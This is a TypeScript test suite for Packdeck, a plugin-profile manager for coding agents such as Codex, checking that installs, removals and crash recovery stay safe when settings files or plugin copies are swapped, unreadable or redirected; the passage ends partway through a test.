// Packdeck's marketplace settings are written before add is sent, so settings it cannot read then stop only that
// install with a notice; the switch itself still finishes and is saved.
test("an unreadable Codex settings file at add stops only the install and the switch is still saved", (t) => {
  const sent: string[][] = [];
  const { engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  engine.off("Work");
  const read = fs.readFileSync;
  t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
    if (calledFrom("readCodexSettings") && calledFrom("registerCodex")) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
    return read(target, options as never);
  });
  sent.length = 0;
  const { effects } = engine.on("Work");
  assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
  assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Packdeck's marketplace settings in") && line.includes("could not be read")), effects.join("\n"));
  assert.equal(engine.status().profiles.find((profile) => profile.name === "Work")?.on, true);
});

// Add looks at the cache after each reading of Codex's settings, so a copy put in place during the first or the last
// reading is not installed over.
test("codex plugin add is not sent over a copy put in place while its settings are read, the first time or the last", (t) => {
  for (const at of [1, 2]) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    });
    engine.off("Work");
    const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
    const [version] = fs.readdirSync(cache);
    const read = fs.readFileSync;
    let reads = 0;
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      const text = read(target, options as never);
      if (calledFrom("readCodexSettings") && calledFrom("registerCodex") && ++reads === at) {
        const aside = path.join(homes.codex, "version-aside");
        fs.renameSync(path.join(cache, version), aside);
        fs.cpSync(aside, path.join(cache, version), { recursive: true });
        fs.rmSync(aside, { recursive: true });
      }
      return text;
    });
    sent.length = 0;
    const { effects } = engine.on("Work");
    assert.equal(reads, at, `the copy was replaced during reading ${at}`);
    assert.deepEqual(sent.filter((args) => args[1] === "add"), [], `reading ${at}`);
    assert.ok(effects.some((line) => line.startsWith("Codex plugin pd-work@packdeck is installed, but this Packdeck library cannot verify it installed that copy")), effects.join("\n"));
    t.mock.restoreAll();
  }
});

// Restore reads the settings that decide the removal and only then looks at the copy again, so a copy replaced during
// that read is not removed.
test("restore sends no Codex removal when the copy is replaced while the settings that decide it are read", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  const [version] = fs.readdirSync(cache);
  const read = fs.readFileSync;
  let reads = 0;
  t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
    const text = read(target, options as never);
    if (calledFrom("readCodexSettings") && calledFrom("restoreCodex") && ++reads === 1) {
      const aside = path.join(homes.codex, "version-aside");
      fs.renameSync(path.join(cache, version), aside);
      fs.cpSync(aside, path.join(cache, version), { recursive: true });
      fs.rmSync(aside, { recursive: true });
    }
    return text;
  });
  sent.length = 0;
  assert.throws(() => engine.restore(), /Codex's copy of pd-work@packdeck changed while Packdeck was checking it; it was not removed/);
  // The last reading follows the one that decides, and the copy is looked at after it.
  assert.equal(reads, 2);
  assert.deepEqual(sent, []);
  assert.ok(fs.existsSync(path.join(cache, version)));
});

// The settings are read again after the first look at the copy: an edit made in place during that look stops add once
// Packdeck's marketplace table no longer names its marketplace, while an edit elsewhere lets add go. After the last
// reading the copy is looked at once more, and the settings place must then still hold the file and version that
// reading read: any change during that look, even an unrelated edit or the same bytes put back as another file, stops
// add and remove.
test("codex settings changed while the copy is checked stop add and remove", (t) => {
  const marketplace = (text: string) => text.replace(/^source = .*$/m, 'source = "C:/elsewhere/marketplace"');
  const unrelated = (text: string) => `# mine\n${text}`;
  const note = (text: string) => text.replace('[plugins."pd-work@packdeck"]\n', '[plugins."pd-work@packdeck"]\nnote = "mine"\n');
  const edits = [
    { step: "add", after: 1, edit: marketplace, replace: false, sent: false },
    { step: "add", after: 1, edit: unrelated, replace: false, sent: true },
    { step: "add", after: 2, edit: unrelated, replace: false, sent: false },
    { step: "add", after: 2, edit: (text: string) => text, replace: true, sent: false },
    { step: "remove", after: 2, edit: note, replace: false, sent: false },
    { step: "remove", after: 2, edit: (text: string) => text, replace: true, sent: false },
  ] as const;
  for (const { step, after, edit, replace, sent: goes } of edits) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
    });
    const config = path.join(homes.codex, "config.toml");
    const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
    const caller = step === "add" ? "registerCodex" : "restoreCodex";
    if (step === "add") engine.off("Work");
    const { readFileSync, readdirSync } = fs;
    let reads = 0;
    let changed = false;
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller)) reads++;
      return readFileSync(target, options as never);
    });
    // The change lands at the first look at the copy after the given reading of the settings: in place, or as another
    // file put where the settings file was.
    t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
      if (reads === after && !changed && calledFrom(caller) && path.resolve(String(target)).toLowerCase().startsWith(path.resolve(cache).toLowerCase())) {
        changed = true;
        const text = edit(readFileSync(config, "utf8"));
        if (replace) {
          fs.renameSync(config, `${config}.aside`);
          fs.writeFileSync(config, text);
          fs.rmSync(`${config}.aside`);
        } else fs.writeFileSync(config, text);
      }
      return readdirSync(target, options as never);
    });
    sent.length = 0;
    if (step === "add") {
      const { effects } = engine.on("Work");
      const label = `${replace ? "replaced" : "edited"} after reading ${after}`;
      assert.equal(changed, true, label);
      assert.deepEqual(sent.filter((args) => args[1] === "add"), goes ? [["plugin", "add", "pd-work@packdeck"]] : [], label);
      if (!goes) assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Packdeck's marketplace settings in") && line.includes("changed while Packdeck was checking its copy")), effects.join("\n"));
    } else {
      const label = replace ? "replaced" : "edited";
      assert.throws(() => engine.restore(), /config\.toml changed while Packdeck was reading it; Codex's copy of pd-work@packdeck was not removed/, label);
      assert.equal(changed, true, label);
      assert.deepEqual(sent, [], label);
      assert.ok(fs.existsSync(cache), label);
      if (!replace) assert.match(fs.readFileSync(config, "utf8"), /note = "mine"/);
    }
    t.mock.restoreAll();
  }
});

// Intent: a virus scanner reading the settings Packdeck just wrote must not stop a profile switch on Windows. It lets go of them
// during the look at the copy that follows the last reading, so only the look at their version can tell.
test("codex settings whose change time Windows moves while the copy is checked stop neither add nor remove", (t) => {
  for (const step of ["add", "remove"] as const) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
    });
    const config = path.join(homes.codex, "config.toml");
    const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
    const caller = step === "add" ? "registerCodex" : "restoreCodex";
    engine.off("Work");
    const close = lateReader(t, (place) => path.dirname(place) === homes.codex && place.endsWith(".tmp"));
    if (step === "remove") engine.on("Work");
    const { readFileSync, readdirSync } = fs;
    let reads = 0;
    let closed = false;
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller)) reads++;
      return readFileSync(target, options as never);
    });
    t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
      if (reads === 2 && !closed && calledFrom(caller) && path.resolve(String(target)).toLowerCase().startsWith(path.resolve(cache).toLowerCase())) {
        closed = true;
        close(config);
      }
      return readdirSync(target, options as never);
    });
    sent.length = 0;
    const said = step === "add" ? engine.on("Work").effects : engine.restore();
    assert.equal(closed, true, step);
    assert.deepEqual(sent.filter((args) => args[1] === step), [["plugin", step, "pd-work@packdeck"]], said.join("\n"));
    t.mock.restoreAll();
  }
});

// Codex's settings are read from the file actually opened, which must be the plain file the place held when it was
// looked at: another file put there between that look and the open is refused before anything in it is read.
test("codex settings replaced as they are opened are not read for add or the last check before remove", (t) => {
  for (const step of ["add", "remove"] as const) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
    });
    const config = path.join(homes.codex, "config.toml");
    const caller = step === "add" ? "registerCodex" : "restoreCodex";
    if (step === "add") engine.off("Work");
    const { openSync, readFileSync } = fs;
    let opens = 0;
    let read = false;
    // For add the first opening is the one replaced, for remove the last check's, the second.
    t.mock.method(fs, "openSync", (target: fs.PathLike, flags?: fs.OpenMode, mode?: fs.Mode) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller) && ++opens === (step === "add" ? 1 : 2)) {
        const text = readFileSync(config, "utf8");
        fs.renameSync(config, `${config}.aside`);
        fs.writeFileSync(config, text);
        fs.rmSync(`${config}.aside`);
      }
      return openSync(target, flags, mode);
    });
    t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller) && opens === (step === "add" ? 1 : 2)) read = true;
      return readFileSync(target, options as never);
    });
    sent.length = 0;
    if (step === "add") {
      const { effects } = engine.on("Work");
      assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
      assert.ok(effects.some((line) => line.startsWith("Codex: did not install pd-work@packdeck, since Packdeck's marketplace settings in") && line.includes("could not be read")), effects.join("\n"));
    } else {
      assert.throws(() => engine.restore(), /config\.toml was replaced as Packdeck opened it; nothing was read there/);
      assert.deepEqual(sent, []);
    }
    assert.equal(read, false, `nothing was read from the file put in place before ${step}`);
    t.mock.restoreAll();
  }
});

// Codex's settings are opened only once their place is confirmed: a settings route that leads elsewhere when add or
// restore comes to read it is refused before anything there is read.
test("codex settings reached elsewhere are not opened before add or the last check before remove", (t) => {
  for (const step of ["add", "remove"] as const) {
    const sent: string[][] = [];
    const { homes, engine } = withRunner(t, (homes, agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
    });
    const caller = step === "add" ? "registerCodex" : "restoreCodex";
    const read = fs.readFileSync;
    const realpath = fs.realpathSync.native;
    let reads = 0;
    let putBack: (() => void) | null = null;
    // The route is pointed elsewhere as the settings reader begins: for add its first reading, for remove its second.
    const reading = t.mock.method(fs, "readFileSync", (target: fs.PathOrFileDescriptor, options?: unknown) => {
      if (calledFrom("readCodexSettings") && calledFrom(caller)) reads++;
      return read(target, options as never);
    });
    const resolving = t.mock.method(fs.realpathSync, "native", (target: fs.PathLike, options?: unknown) => {
      if (!putBack && calledFrom("readCodexSettings") && calledFrom(caller) && reads === (step === "add" ? 0 : 1)) putBack = moveCodexHome(homes);
      return realpath(target, options as never);
    });
    sent.length = 0;
    if (step === "add") {
      engine.on("Work");
      assert.deepEqual(sent.filter((args) => args[1] === "add"), []);
      assert.equal(reads, 0);
    } else {
      assert.throws(() => engine.restore(), /config\.toml is no longer at/);
      assert.deepEqual(sent, []);
      assert.equal(reads, 1);
    }
    assert.ok(putBack, `the settings route was pointed elsewhere before ${step}`);
    reading.mock.restore();
    resolving.mock.restore();
    putBack!();
  }
});

// A Codex install restore puts off keeps its settings by the journal's own record, even when the configured Codex home
// leads elsewhere by the time those settings are put back.
test("restore keeps a put-off Codex install's settings though the Codex home then leads to another folder", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "codex-first"), path.join(root, "codex-second")];
  fs.mkdirSync(first);
  fs.mkdirSync(second);
  fs.symlinkSync(first, homes.codex, "junction");
  const sent: string[][] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "codex") sent.push(args);
      if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
      if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const config = path.join(fs.realpathSync.native(first), "config.toml");
  const readdir = fs.readdirSync;
  let pointed = false;
  // Restore cannot list the copy, so it puts the install off; the Codex home is pointed at another folder right then.
  const listing = t.mock.method(fs, "readdirSync", (target: fs.PathLike, options?: unknown) => {
    if (path.basename(String(target)) === "pd-work" && calledFrom("restoreCodex")) {
      if (!pointed) {
        pointed = true;
        fs.unlinkSync(homes.codex);
        fs.symlinkSync(second, homes.codex, "junction");
      }
      throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
    }
    return readdir(target, options as never);
  });
  sent.length = 0;
  engine.restore();
  assert.equal(pointed, true);
  assert.deepEqual(sent, []);
  assert.match(fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "", /\[plugins\."pd-work@packdeck"\]/);
  listing.mock.restore();
  fs.unlinkSync(homes.codex);
  fs.symlinkSync(first, homes.codex, "junction");
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
});

// Source: the rule that a settings file that is there but cannot be read is reported, never read as missing; read as
// missing, profiles.json would let Restore finish without checking any plugin. A folder that cannot be searched is one
// way a file that is there cannot be looked at.
test("profiles that cannot be read are reported, never read as no profiles", { skip: (process.platform === "win32" && "Windows has no search permission on a folder") || (process.getuid?.() === 0 && "the superuser searches any folder") }, (t) => {
  const home = plainFolder("packdeck-profiles-");
  t.after(() => {
    fs.chmodSync(home, 0o700);
    fs.rmSync(home, { recursive: true, force: true });
  });
  fs.writeFileSync(path.join(home, "profiles.json"), JSON.stringify([{ name: "Work", members: [], on: true }]) + "\n");
  fs.chmodSync(home, 0o600);
  assert.throws(() => loadProfiles(home), { code: "EACCES" });
});

// Source: the same rule, checked for every way a read can end: a file read whole, a missing file or folder, a plain file
// where a folder should be, a file that is not JSON, a folder where the file should be, and every error code Node names.
// Only a file or folder that is not there reads as missing; everything else is reported.
test("a settings file reads as missing only when it is not there, however its read ends", (t) => {
  const root = plainFolder("packdeck-settings-read-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const missing = { version: 1, files: {}, takeovers: [] };
  const saved = { version: 1, files: {}, takeovers: [], agentHomes: { codex: [path.join(root, "codex")] } };
  const home = (name: string) => {
    const folder = path.join(root, name);
    fs.mkdirSync(folder);
    return folder;
  };
  const read = home("read");
  fs.writeFileSync(path.join(read, "state.json"), JSON.stringify(saved, null, 2) + "\n");
  assert.deepEqual(loadState(read), saved);
  assert.deepEqual(loadState(home("no-file")), missing);
  assert.deepEqual(loadState(path.join(root, "no-folder")), missing);
  fs.writeFileSync(path.join(root, "plain-file"), "");
  assert.deepEqual(loadState(path.join(root, "plain-file")), missing);
  // A write cut short leaves part of the file.
  const cut = home("cut");
  fs.writeFileSync(path.join(cut, "state.json"), JSON.stringify(saved, null, 2).slice(0, 40));
  assert.throws(() => loadState(cut), { name: "PackdeckError", message: "state.json is not valid JSON; fix it or put back a working copy in the Packdeck folder" });
  const folder = home("folder");
  fs.mkdirSync(path.join(folder, "state.json"));
  assert.throws(() => loadState(folder), { code: "EISDIR" });

  // Every other way a read can fail is one this computer may not produce on demand, so the read is made to fail with
  // each code Node knows.
  const failing = home("failing");
  fs.writeFileSync(path.join(failing, "state.json"), JSON.stringify(saved) + "\n");
  const readFile = fs.readFileSync;
  let code = "";
  t.mock.method(fs, "readFileSync", (file: fs.PathOrFileDescriptor, options?: unknown) => {
    if (String(file) === path.join(failing, "state.json")) throw Object.assign(new Error(`${code}: failed`), { code });
    return readFile(file, options as never);
  });
  const codes = Object.keys(os.constants.errno);
  assert.ok(codes.length > 40, "Node names its error codes");
  for (code of codes) {
    if (code === "ENOENT" || code === "ENOTDIR") assert.deepEqual(loadState(failing), missing, code);
    else assert.throws(() => loadState(failing), { code }, code);
  }
});

// Intent: "consent must not return without a new yes" in a real Apply: a profile-only set, interrupted while its whole generated
// tree is put back, takes the yes back with Parts deny; finishing it then rebuilds the plugin without the part, and the saved
// tree never reaches the live path with the part still in it.
for (const stoppedAt of ["the whole tree", "a plugin inside it"] as const) test(`an interrupted Apply with no ledger step never puts the saved generated tree back with a withdrawn part, stopped at ${stoppedAt}`, (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  assert.ok(fs.existsSync(path.join(plugin, ".mcp.json")));
  const generated = path.join(homes.packdeck, "generated");
  const pending = path.join(homes.packdeck, ".plugin-write.json");
  const history = path.join(homes.packdeck, "plugin-history.json");
  const blocked = { on: true };
  const rename = fs.renameSync;
  const live: boolean[] = [];
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (blocked.on && String(to) === history) throw new Error("could not save History");
    if (blocked.on && stoppedAt === "the whole tree" && String(from) === generated && /\.discard$/.test(String(to))) throw new Error("could not put back the generated tree");
    if (blocked.on && stoppedAt === "a plugin inside it" && String(to) === plugin && /\.plugin-backup-/.test(String(from))) throw new Error("could not put back the generated tree");
    rename(from, to);
    if (String(to) === generated) live.push(fs.existsSync(path.join(plugin, ".mcp.json")));
  });
  assert.throws(() => engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] }), /could not save History/);
  assert.ok(fs.existsSync(pending), "the interrupted write is still pending");
  const steps = JSON.parse(fs.readFileSync(pending, "utf8")).steps as { file: string }[];
  assert.ok(steps.some((step) => step.file === generated), "the whole generated tree is the step left to put back");
  assert.equal(steps.some((step) => step.file.startsWith(`${generated}${path.sep}`)), stoppedAt === "a plugin inside it", "the plugin steps inside it are left only when the stop was among them");
  engine.denyPart(id);
  assert.equal(JSON.parse(fs.readFileSync(pending, "utf8")).refresh, true, "the rebuild is owed although no ledger step existed");
  blocked.on = false;
  live.length = 0;
  engine.createProfile("Other");
  t.mock.restoreAll();
  assert.deepEqual(live, [false], "the saved tree is never reachable with the withdrawn part");
  assert.equal(fs.existsSync(pending), false);
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false);
});

// Intent: the finished recovery of a whole generated tree "preserves unowned or changed files" (docs/plugins.md, Recovery): it
// takes out only the plugins Packdeck published, so a folder someone else put in the marketplace stays.
// Interrupts a real Apply so the saved whole generated tree is put back after a Parts deny.
function interruptedApply(t: test.TestContext, between?: (homes: ReturnType<typeof defaultHomes>, engine: ReturnType<typeof openEngine>) => void) {
  const ctx = withRunner(t, () => {});
  const { homes, engine, plugin, notes } = ctx;
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  between?.(homes, engine);
  const generated = path.join(homes.packdeck, "generated");
  const pending = path.join(homes.packdeck, ".plugin-write.json");
  const history = path.join(homes.packdeck, "plugin-history.json");
  const rename = fs.renameSync;
  const block = { retire: true, history: true, put: false };
  const live: boolean[] = [];
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (block.history && String(to) === history) throw new Error("could not save History");
    if (block.retire && String(from) === generated && /\.discard$/.test(String(to))) throw new Error("could not put back the generated tree");
    if (block.put && String(to) === generated && /plugin-history/.test(String(from))) throw new Error("stopped before the saved tree was put back");
    rename(from, to);
    if (String(to) === generated) live.push(fs.existsSync(path.join(plugin, ".mcp.json")));
  });
  assert.throws(() => engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] }), /could not save History/);
  return { ...ctx, id, generated, pending, block, live };
}

test("recovery of a whole generated tree takes out only the plugins Packdeck published", (t) => {
  const { homes, engine, plugin, id, pending, block, live } = interruptedApply(t, (homes) => {
    const outside = path.join(homes.packdeck, "generated", "marketplace", "plugins", "somebody-elses");
    fs.mkdirSync(outside, { recursive: true });
    fs.writeFileSync(path.join(outside, "plugin.txt"), "not Packdeck's\n");
  });
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  live.length = 0;
  engine.createProfile("Other");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  assert.equal(fs.readFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "somebody-elses", "plugin.txt"), "utf8"), "not Packdeck's\n");
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false, "Packdeck's own plugin was rebuilt without the withdrawn part");
  assert.deepEqual(live, [false]);
});

// Intent: the same rule when the saved tree was edited after the set saved it: recovery does not adopt it, it keeps it and the record.
test("recovery of a whole generated tree refuses a saved copy that was edited and keeps the edit", (t) => {
  const { homes, engine, id, pending, block } = interruptedApply(t);
  engine.denyPart(id);
  const saved = path.join(homes.packdeck, "plugin-history");
  const set = fs.readdirSync(saved).find((name) => name.startsWith("set-"))!;
  const edited = path.join(saved, set, "before", "generated", "marketplace", "edited-by-hand.txt");
  fs.mkdirSync(path.dirname(edited), { recursive: true });
  fs.writeFileSync(edited, "mine\n");
  block.retire = false;
  block.history = false;
  assert.throws(() => engine.createProfile("Other"), /recovery copy|changed outside Packdeck|missing or changed/);
  t.mock.restoreAll();
  assert.equal(fs.readFileSync(edited, "utf8"), "mine\n");
  assert.ok(fs.existsSync(pending), "the record is kept");
});

// Intent: "recovery discards no data Packdeck did not write": a live tree that holds a file nobody in the set wrote is moved
// beside the folder and kept, not deleted with the set's own leftovers.
test("recovery of a whole generated tree keeps a live tree that holds something the set never wrote", (t) => {
  const { homes, engine, id, generated, pending, block } = interruptedApply(t);
  engine.denyPart(id);
  const mine = path.join(generated, "marketplace", "mine.txt");
  fs.writeFileSync(mine, "not Packdeck's\n");
  block.retire = false;
  block.history = false;
  engine.createProfile("Other");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  const kept = fs.readdirSync(homes.packdeck).filter((name) => name.startsWith(".plugin-kept-"));
  assert.equal(kept.length, 1, "the tree is kept beside the folder");
  assert.equal(fs.readFileSync(path.join(homes.packdeck, kept[0]!, "marketplace", "mine.txt"), "utf8"), "not Packdeck's\n");
  assert.equal(fs.existsSync(path.join(generated, "marketplace", "mine.txt")), false, "it is off the live path");
});

// Intent: a recovery interrupted after the live tree was taken away, then started by an engine that has made an empty
// generated folder again, still finishes without ever publishing the withdrawn part ("make startup respect the pending move").
test("recovery of a whole generated tree resumes after a new engine made an empty folder in its place", (t) => {
  const { homes, engine, plugin, id, generated, pending, block, live } = interruptedApply(t);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  block.put = true;
  assert.throws(() => engine.createProfile("Other"), /stopped before the saved tree was put back/);
  assert.equal(fs.existsSync(generated), false, "the live tree is off the live path");
  fs.mkdirSync(generated);
  block.put = false;
  live.length = 0;
  engine.createProfile("Another");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  assert.deepEqual(live, [false]);
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false);
  assert.ok(fs.existsSync(path.join(plugin, ".claude-plugin", "plugin.json")), "the plugin was rebuilt");
  assert.ok(homes.packdeck);
});

// Intent: the recovery can be stopped and started again at any point (approved retry behavior). Each stop below is followed by a
// fresh engine on the same home, and the saved tree never reaches the live path with the withdrawn part in it.
function stopRecovery(t: test.TestContext, when: (from: string, to: string, armed: { on: boolean }) => "before" | "after" | undefined) {
  const ctx = interruptedApply(t);
  const { homes, engine, id, block, pending, plugin, live, generated } = ctx;
  engine.denyPart(id);
  live.length = 0;
  block.retire = false;
  block.history = false;
  const rename = fs.renameSync;
  const armed = { on: false };
  const stop = { on: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    const at = stop.on ? when(String(from), String(to), armed) : undefined;
    if (at === "before") throw new Error("stopped by the test");
    rename(from, to);
    if (String(to) === generated) live.push(fs.existsSync(path.join(plugin, ".mcp.json")));
    if (at === "after") throw new Error("stopped by the test");
  });
  assert.throws(() => engine.createProfile("Other"), /stopped by the test/);
  stop.on = false;
  const root = path.dirname(homes.packdeck);
  const again = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner: { run: () => success } });
  again.createProfile("Another");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  assert.equal(fs.existsSync(path.join(plugin, ".mcp.json")), false);
  assert.ok(live.length > 0 && live.every((reachable) => !reachable), "the saved tree is never reachable with the withdrawn part");
  assert.deepEqual(fs.readdirSync(homes.packdeck).filter((name) => name.startsWith(".plugin-kept-")), [], "Packdeck's own rebuild is not kept aside");
  const history = path.join(homes.packdeck, "plugin-history");
  const strips = fs.readdirSync(history, { recursive: true }).filter((name) => String(name).endsWith(".strip"));
  assert.deepEqual(strips, [], "the stripped plugins are removed once the recovery finishes");
  assert.ok(fs.existsSync(path.join(plugin, ".claude-plugin", "plugin.json")), "the plugin was rebuilt");
}

test("recovery of a whole generated tree finishes through a fresh engine after it stopped right after the saved tree was put back", (t) => {
  stopRecovery(t, (from, to) => (/plugin-history/.test(from) && /[\\/]generated$/.test(to) ? "after" : undefined));
});

test("recovery of a whole generated tree finishes through a fresh engine after it stopped inside the strip of the saved copy", (t) => {
  stopRecovery(t, (_from, to) => (/\.strip[\\/]/.test(to) ? "after" : undefined));
});

// Intent: "preserve outside files": a saved plugin folder replaced by another with the same bytes after it was recorded is kept.
test("recovery of a whole generated tree keeps a saved plugin folder that was swapped for a copy with the same bytes", (t) => {
  const { homes, engine, id, block, pending } = interruptedApply(t);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  const rename = fs.renameSync;
  let swapped = false;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    // The moment the strip is recorded, someone replaces a recorded saved plugin with a folder of the same bytes.
    if (!swapped && String(to) === pending && fs.readFileSync(String(from), "utf8").includes('"slots"')) {
      swapped = true;
      const history = path.join(homes.packdeck, "plugin-history");
      const set = fs.readdirSync(history).find((name) => name.startsWith("set-"))!;
      const saved = path.join(history, set, "before", "generated", "marketplace", "plugins", "pd-work");
      fs.cpSync(saved, `${saved}.copy`, { recursive: true });
      fs.rmSync(saved, { recursive: true });
      rename(`${saved}.copy`, saved);
    }
    rename(from, to);
  });
  assert.throws(() => engine.createProfile("Other"), /is not the folder that was recorded/);
  t.mock.restoreAll();
  assert.ok(swapped);
  assert.ok(fs.existsSync(pending), "the record is kept");
});

// Intent: "preserve outside files": when the recovery is stopped inside its strip and the moved-aside plugin is replaced by a
// copy with the same bytes, the cleanup that follows does not delete that copy.
test("recovery cleanup keeps a moved-aside saved plugin that was replaced by a copy with the same bytes", (t) => {
  const { homes, engine, id, block } = interruptedApply(t);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  const rename = fs.renameSync;
  const stop = { on: true };
  let aside = "";
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (stop.on && /\.strip[\\/]/.test(String(to))) {
      aside = String(to);
      throw new Error("stopped by the test");
    }
  });
  assert.throws(() => engine.createProfile("Other"), /stopped by the test/);
  stop.on = false;
  assert.ok(aside, "the strip moved a plugin aside");
  fs.cpSync(aside, `${aside}.copy`, { recursive: true });
  fs.rmSync(aside, { recursive: true });
  rename(`${aside}.copy`, aside);
  const root = path.dirname(homes.packdeck);
  const again = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner: { run: () => success } });
  try { again.createProfile("Another"); } catch { /* a refusal is fine: the copy must still be there */ }
  t.mock.restoreAll();
  const history = path.join(homes.packdeck, "plugin-history");
  const kept = fs.readdirSync(homes.packdeck).filter((name) => name.startsWith(".plugin-kept-"));
  const found = kept.map((name) => path.join(homes.packdeck, name)).flatMap((dir) => fs.readdirSync(dir, { recursive: true }).map((name) => path.join(dir, String(name)))).filter((place) => /pd-work$/.test(place));
  assert.ok(found.length > 0, "the replaced copy was kept beside the live folder, not deleted");
  assert.ok(found.every((place) => !place.startsWith(history)), "and it is outside the History copy that pruning and Undo remove whole");
  assert.deepEqual(fs.readdirSync(history, { recursive: true }).filter((name) => /\.strip/.test(String(name))), [], "nothing is left under History for them to delete");
});

// Intent: "History and Undo": a recovery that rebuilt the generated tree does not leave the newest set unable to be undone.
test("Undo of the newest set still works after a recovery rebuilt the generated tree", (t) => {
  const ctx = withRunner(t, () => {});
  const { homes, engine, notes } = ctx;
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const first = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
  const generated = path.join(homes.packdeck, "generated");
  const history = path.join(homes.packdeck, "plugin-history.json");
  const rename = fs.renameSync;
  const block = { retire: true, history: true };
